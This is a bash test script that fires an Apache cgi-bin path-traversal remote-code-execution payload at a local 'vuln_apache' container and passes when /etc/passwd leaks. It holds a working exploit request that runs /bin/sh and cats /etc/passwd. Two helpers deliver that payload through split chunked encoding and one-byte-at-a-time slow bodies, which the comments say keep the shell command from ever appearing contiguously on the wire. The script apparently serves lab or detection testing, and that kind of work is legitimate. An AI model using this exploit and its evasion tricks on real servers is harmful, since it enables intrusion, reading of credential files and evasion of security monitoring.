#!/bin/bash
PORT=8080
BASE="http://localhost:$PORT"
PASS=0
FAIL=0
RCE_TARGET="/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh"
RCE_BODY=$'echo\ncat /etc/passwd\n'
FP_TARGET="/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/cgi-bin/test_cgi.sh"
FP_BODY=$'printf FPTEST\n'

ensure_apache() {
    docker start vuln_apache >/dev/null 2>&1 || true
    sleep 1
}

# check <name> <log> [expect] — expect is yes|no leak of /etc/passwd (default yes)
check() {
    local name="$1"; local log="$2"; local expect="${3:-yes}"
    local leak=no
    grep -q "root:x:" "$log" && leak=yes
    if [ "$leak" = "$expect" ]; then
        echo "PASS: $name (leak=$leak)"
        PASS=$((PASS+1))
    else
        echo "FAIL: $name (expected leak=$expect, got $leak)"
        FAIL=$((FAIL+1))
    fi
}

# chunked_rce <name> <framing> [expect] — POST the RCE command body with the
# given raw chunked framing. The wire carries only chunk-size lines + fragments,
# so the shell command never appears contiguously.
chunked_rce() {
    local name="$1"; local framing="$2"; local expect="${3:-yes}"
    local log="$DIR/$name.log"
    {
        printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$RCE_TARGET" "$PORT"
        printf '%s' "$framing"
    } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" "$expect"
}

# slow_rce <name> <body-chunks> <delay> [expect] — deliver the RCE body one
# small chunk at a time (slowbody-style); command bytes are spread across many
# writes.
slow_rce() {
    local name="$1"; local body="$2"; local delay="$3"; local expect="${4:-yes}"
    local log="$DIR/$name.log"
    {
        printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: %s\r\nConnection: close\r\n\r\n' "$RCE_TARGET" "$PORT" "${#body}"
        for ((i=0; i<${#body}; i++)); do
            printf '%s' "${body:i:1}"
            sleep "$delay"
        done
    } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" "$expect"
}

finish() {
    echo ""
    echo "Results: $PASS passed, $FAIL failed"
    exit $FAIL
}

. "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/../netlib.sh"